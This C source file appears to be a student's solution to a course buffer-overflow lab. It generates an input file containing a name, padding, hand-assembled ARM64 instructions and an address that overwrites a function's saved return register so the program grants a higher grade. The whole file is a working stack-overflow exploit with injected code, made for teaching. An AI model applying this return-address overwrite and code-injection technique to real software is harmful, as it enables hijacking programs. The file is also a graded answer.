/*--------------------------------------------------------------------*/
/* createdataB.c                                                      */
/* Produces a file called dataB with the student name, a nullbyte,    */
/* padding to overrun the stack, and the address of the instruction   */
/* in main to get a B, the latter of which will overwrite getName's   */
/* stored x30.                                                        */
/* Author: Lakshit Ahuja                                              */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"


/* writes to file dataB. Returns 0 for success. */
int main() {
    FILE *psFile;
    size_t i;
    unsigned long ulData;
    unsigned int uiData;
    psFile = fopen("dataB", "w");

    /* Name initially written with null terminating character. */
    fprintf(psFile, "Lakshit Ahuja");
    putc('\0', psFile);

    uiData = MiniAssembler_mov(1, 0x420044);
    fwrite(&uiData, sizeof (unsigned int), 1, psFile);

    uiData = MiniAssembler_mov(0, 0x41);
    fwrite(&uiData, sizeof (unsigned int), 1, psFile);
    
    uiData = MiniAssembler_strb(0, 1);
    fwrite(&uiData, sizeof (unsigned int), 1, psFile);

    uiData = MiniAssembler_mov(30, 0x40089c);
    fwrite(&uiData, sizeof (unsigned int), 1, psFile);

    for (i = 0; i < (48 - 14 - 4 * sizeof(unsigned int)); i++)
        putc('\0', psFile);

    ulData = 0x420066;
    fwrite(&ulData, sizeof(unsigned long), 1, psFile);

    return 0;
}